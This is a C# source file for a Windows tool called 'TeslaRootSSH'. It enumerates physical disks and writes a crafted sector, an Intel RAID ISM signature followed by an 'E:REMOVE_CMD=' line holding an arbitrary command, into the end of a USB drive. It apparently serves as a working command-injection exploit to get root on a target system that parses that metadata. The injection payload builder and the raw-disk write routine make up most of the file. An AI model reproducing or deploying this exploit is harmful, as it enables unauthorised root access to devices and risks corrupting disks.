using System;
using System.Collections.Generic;
using System.IO;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.Json;

namespace TeslaRootSSH;

public sealed class DiskInfo
{
    public int Index { get; set; }
    public string Model { get; set; } = "";
    public long Size { get; set; }
    public string Interface { get; set; } = "";
    public string Media { get; set; } = "";
    public long Sectors => Size / 512;
    public long Lba => Sectors - 2;
    public bool Removable => Media.Contains("Removable", StringComparison.OrdinalIgnoreCase)
                             || Interface.Contains("USB", StringComparison.OrdinalIgnoreCase);
    public string Label => $"PhysicalDrive{Index} | {Model} | {Size / 1e9:F1} GB | {Sectors} 扇区";
}

public static class UsbDisk
{
    private const string Sig = "Intel Raid ISM Cfg Sig. ";

    public static byte[] BuildPayload(string cmd)
    {
        var payload = Encoding.UTF8.GetBytes(Sig + "\nE:REMOVE_CMD=" + cmd + "\n");
        if (payload.Length > 512) throw new ArgumentException("命令过长");
        var buf = new byte[512];
        Array.Copy(payload, buf, payload.Length);
        return buf;
    }

    // 枚举物理磁盘（PowerShell Win32_DiskDrive -> JSON）
    public static List<DiskInfo> List()
    {
        var list = new List<DiskInfo>();
        string ps = "Get-CimInstance Win32_DiskDrive | Select-Object Index,Model,Size,InterfaceType,MediaType | ConvertTo-Json -Compress";
        string o;
        try
        {
            var psi = new System.Diagnostics.ProcessStartInfo
            {
                FileName = "powershell.exe",
                RedirectStandardOutput = true,
                RedirectStandardError = true,
                UseShellExecute = false,
                CreateNoWindow = true,
                StandardOutputEncoding = Encoding.UTF8,
                StandardErrorEncoding = Encoding.UTF8
            };
            psi.ArgumentList.Add("-NoProfile");
            psi.ArgumentList.Add("-Command");
            psi.ArgumentList.Add(ps);
            using var p = System.Diagnostics.Process.Start(psi)!;
            o = p.StandardOutput.ReadToEnd();
            p.StandardError.ReadToEnd();
            if (!p.WaitForExit(20000)) { try { p.Kill(true); } catch { } return list; }
        }
        catch { return list; }
        if (string.IsNullOrWhiteSpace(o)) return list;
        o = o.Trim();
        try
        {
            if (o.StartsWith("["))
            {
                using var doc = JsonDocument.Parse(o);
                foreach (var e in doc.RootElement.EnumerateArray()) list.Add(Parse(e));
            }
            else
            {
                using var doc = JsonDocument.Parse(o);
                list.Add(Parse(doc.RootElement));
            }
        }
        catch { }
        return list;
    }

    private static DiskInfo Parse(JsonElement e)
    {
        long size = 0;
        if (e.TryGetProperty("Size", out var s))
        {
            if (s.ValueKind == JsonValueKind.Number) size = s.GetInt64();
            else long.TryParse(s.ToString(), out size);
        }
        return new DiskInfo
        {
            Index = e.TryGetProperty("Index", out var i) ? i.GetInt32() : 0,
            Model = e.TryGetProperty("Model", out var m) ? (m.GetString() ?? "").Trim() : "",
            Size = size,
            Interface = e.TryGetProperty("InterfaceType", out var it) ? (it.GetString() ?? "") : "",
            Media = e.TryGetProperty("MediaType", out var mt) ? (mt.GetString() ?? "") : ""
        };
    }

    // ── Win32 ──
    [DllImport("kernel32.dll", SetLastError = true, CharSet = CharSet.Unicode)]
    private static extern IntPtr CreateFileW(string name, uint access, uint share, IntPtr sec, uint disp, uint flags, IntPtr tmpl);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool ReadFile(IntPtr h, byte[] buf, uint n, out uint read, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool WriteFile(IntPtr h, byte[] buf, uint n, out uint written, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool SetFilePointerEx(IntPtr h, long dist, out long newptr, uint method);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool DeviceIoControl(IntPtr h, uint code, IntPtr inb, uint inl, out long outb, uint outl, out uint ret, IntPtr ov);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool FlushFileBuffers(IntPtr h);
    [DllImport("kernel32.dll", SetLastError = true)]
    private static extern bool CloseHandle(IntPtr h);

    private const uint GENERIC_READ = 0x80000000, GENERIC_WRITE = 0x40000000;
    private const uint FILE_SHARE_READ = 1, FILE_SHARE_WRITE = 2;
    private const uint OPEN_EXISTING = 3;
    private const uint IOCTL_DISK_GET_LENGTH_INFO = 0x0007405C;
    private const uint FILE_BEGIN = 0;

    private static string Dev(int index) => @"\\.\PhysicalDrive" + index;

    private static long DiskLength(IntPtr h)
    {
        if (DeviceIoControl(h, IOCTL_DISK_GET_LENGTH_INFO, IntPtr.Zero, 0, out long len, 8, out _, IntPtr.Zero))
            return len;
        return 0;
    }

    public sealed class OpResult { public bool Ok; public string Msg = ""; public long Lba; public string Backup = ""; public byte[]? Sector; }

    public static OpResult Inspect(int index)
    {
        var r = new OpResult();
        var h = CreateFileW(Dev(index), GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Msg = "打不开磁盘（需管理员）"; return r; }
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            long lba = len / 512 - 2;
            SetFilePointerEx(h, lba * 512, out _, FILE_BEGIN);
            var buf = new byte[512];
            ReadFile(h, buf, 512, out uint read, IntPtr.Zero);
            r.Lba = lba; r.Sector = buf;
            var txt = Encoding.UTF8.GetString(buf);
            r.Ok = true;
            r.Msg = txt.Contains("E:REMOVE_CMD=") ? "本盘已含触发命令" : "本盘末区为空/非触发盘";
            return r;
        }
        finally { CloseHandle(h); }
    }

    public static OpResult Write(int index, string cmd, bool allowSystem = false)
    {
        var r = new OpResult();
        if (index == 0 && !allowSystem) { r.Msg = "拒绝写磁盘 0（系统盘）。请插入 U 盘后重选。"; return r; }
        var h = CreateFileW(Dev(index), GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Msg = "打不开磁盘（需管理员权限）"; return r; }
        try
        {
            long len = DiskLength(h);
            if (len <= 0) { r.Msg = "读不到磁盘大小"; return r; }
            long lba = len / 512 - 2;
            long off = lba * 512;
            // 备份原扇区
            SetFilePointerEx(h, off, out _, FILE_BEGIN);
            var orig = new byte[512];
            ReadFile(h, orig, 512, out _, IntPtr.Zero);
            var bdir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "TeslaRootSSH", "backups");
            Directory.CreateDirectory(bdir);
            var bname = $"PhysicalDrive{index}_LBA{lba}_{DateTime.Now:yyyyMMdd_HHmmss}.bak";
            File.WriteAllBytes(Path.Combine(bdir, bname), orig);
            // 写入
            var payload = BuildPayload(cmd);
            SetFilePointerEx(h, off, out _, FILE_BEGIN);
            WriteFile(h, payload, 512, out _, IntPtr.Zero);
            FlushFileBuffers(h);
            // 回读校验
            SetFilePointerEx(h, off, out _, FILE_BEGIN);
            var back = new byte[512];
            ReadFile(h, back, 512, out _, IntPtr.Zero);
            bool same = true;
            for (int i = 0; i < 512; i++) if (back[i] != payload[i]) { same = false; break; }
            if (!same)
            {
                SetFilePointerEx(h, off, out _, FILE_BEGIN);
                WriteFile(h, orig, 512, out _, IntPtr.Zero);
                FlushFileBuffers(h);
                r.Msg = "回读校验失败，已写回原扇区";
                return r;
            }
            r.Ok = true; r.Lba = lba; r.Backup = bname;
            r.Msg = $"成功：只写末 512 字节(LBA {lba})，未清空 U 盘。";
            return r;
        }
        finally { CloseHandle(h); }
    }

    public static OpResult Restore(int index)
    {
        var r = new OpResult();
        var bdir = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData), "TeslaRootSSH", "backups");
        var files = Directory.Exists(bdir) ? Directory.GetFiles(bdir, $"PhysicalDrive{index}_LBA*.bak") : Array.Empty<string>();
        if (files.Length == 0) { r.Msg = "没有该盘的扇区备份"; return r; }
        Array.Sort(files);
        var data = File.ReadAllBytes(files[^1]);
        var h = CreateFileW(Dev(index), GENERIC_READ | GENERIC_WRITE, FILE_SHARE_READ | FILE_SHARE_WRITE, IntPtr.Zero, OPEN_EXISTING, 0, IntPtr.Zero);
        if (h == new IntPtr(-1)) { r.Msg = "打不开磁盘（需管理员）"; return r; }
        try
        {
            long len = DiskLength(h); long lba = len / 512 - 2;
            SetFilePointerEx(h, lba * 512, out _, FILE_BEGIN);
            WriteFile(h, data, 512, out _, IntPtr.Zero);
            FlushFileBuffers(h);
            r.Ok = true; r.Lba = lba; r.Msg = "已恢复原扇区：" + Path.GetFileName(files[^1]);
            return r;
        }
        finally { CloseHandle(h); }
    }
}
